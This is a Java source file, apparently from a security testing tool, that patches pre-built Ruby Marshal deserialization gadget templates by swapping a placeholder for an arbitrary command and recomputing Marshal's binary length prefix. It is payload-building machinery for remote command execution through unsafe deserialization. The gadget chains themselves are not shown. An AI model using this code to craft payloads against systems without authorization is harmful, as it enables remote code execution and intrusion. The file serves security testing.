package com.b3xal.headeranalyzer.deser;

import java.io.ByteArrayOutputStream;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;

/**
 * Rewrites the fixed placeholder command string baked into a pre-generated Ruby Marshal gadget
 * template (see {@link GadgetPayloadStore}, {@code scripts/build-ruby-deser-payloads.sh}) with
 * the analyst's real command, recomputing Marshal's own packed-integer string-length prefix.
 * Ruby's Marshal format (docs.ruby-lang.org/en/master/marshal_rdoc.html) encodes a string as
 * {@code I"<packed-int length><raw bytes>}: small lengths (0..122) take one byte ({@code n+5}),
 * larger ones take a byte-count byte plus little-endian payload. Unlike PHP's decimal-ASCII
 * {@code s:N:"..."} prefix, this one is binary and MUST be recomputed, not string-replaced, a
 * length mismatch produces a corrupt stream a real {@code Marshal.load} rejects outright.
 */
public final class RubyMarshalPatcher {
    private RubyMarshalPatcher() {}

    /** Returns the template with {@code placeholder} replaced by {@code newCommand} inside its
     * Marshal {@code I"..."} string wrapper, or {@code null} if the placeholder/header shape
     * isn't found exactly as expected (a changed template, a corrupted resource), callers must
     * treat that as "this chain is unavailable", never send a payload that didn't verifiably
     * patch. */
    public static byte[] patch(byte[] template, String placeholder, String newCommand) {
        byte[] marker = placeholder.getBytes(StandardCharsets.UTF_8);
        int at = indexOf(template, marker);
        if (at < 0) return null;

        // The length prefix directly precedes the placeholder bytes, which directly follows the
        // 2-byte "I\"" (IVAR string) header. Scan the short window immediately before `at` for a
        // header whose decoded length prefix both ends exactly at `at` AND declares exactly the
        // placeholder's own length, so a coincidental "I\"" elsewhere is never mistaken for it.
        int headerStart = -1, prefixBytes = -1;
        for (int i = Math.max(0, at - 8); i <= at - 2; i++) {
            if (template[i] == 'I' && template[i + 1] == '"') {
                int[] decoded = decodeLength(template, i + 2);
                if (decoded[0] == marker.length && i + 2 + decoded[1] == at) {
                    headerStart = i;
                    prefixBytes = decoded[1];
                    break;
                }
            }
        }
        if (headerStart < 0) return null;
        int lengthPrefixAt = headerStart + 2;

        byte[] newBytes = newCommand.getBytes(StandardCharsets.UTF_8);
        byte[] newPrefix = encodeLength(newBytes.length);

        ByteArrayOutputStream out = new ByteArrayOutputStream();
        out.write(template, 0, lengthPrefixAt);
        out.writeBytes(newPrefix);
        out.writeBytes(newBytes);
        int tailAt = at + marker.length;
        out.write(template, tailAt, template.length - tailAt);
        return out.toByteArray();
    }

    /** {length, bytesConsumed}, or {-1, 1} if {@code at} isn't a valid non-negative Marshal
     * packed-int (string lengths are never negative, so a negative decode is simply a shape
     * mismatch for the caller to reject, not a value to use). */
    private static int[] decodeLength(byte[] data, int at) {
        if (at >= data.length) return new int[]{-1, 1};
        int first = data[at];
        if (first == 0) return new int[]{0, 1};
        if (first >= 6) return new int[]{first - 5, 1}; // 1..122 encoded as byte 6..127
        if (first >= 1 && first <= 5 && at + first < data.length) { // positive multi-byte count
            int value = 0;
            for (int i = 0; i < first; i++) value |= (data[at + 1 + i] & 0xFF) << (8 * i);
            return new int[]{value, 1 + first};
        }
        return new int[]{-1, 1};
    }

    private static byte[] encodeLength(int n) {
        if (n == 0) return new byte[]{0};
        if (n >= 1 && n <= 122) return new byte[]{(byte) (n + 5)};
        List<Byte> bytes = new ArrayList<>();
        int v = n;
        while (v != 0) { bytes.add((byte) (v & 0xFF)); v >>>= 8; }
        byte[] out = new byte[bytes.size() + 1];
        out[0] = (byte) bytes.size();
        for (int i = 0; i < bytes.size(); i++) out[i + 1] = bytes.get(i);
        return out;
    }

    private static int indexOf(byte[] haystack, byte[] needle) {
        outer:
        for (int i = 0; i <= haystack.length - needle.length; i++) {
            for (int j = 0; j < needle.length; j++) if (haystack[i + j] != needle[j]) continue outer;
            return i;
        }
        return -1;
    }
}
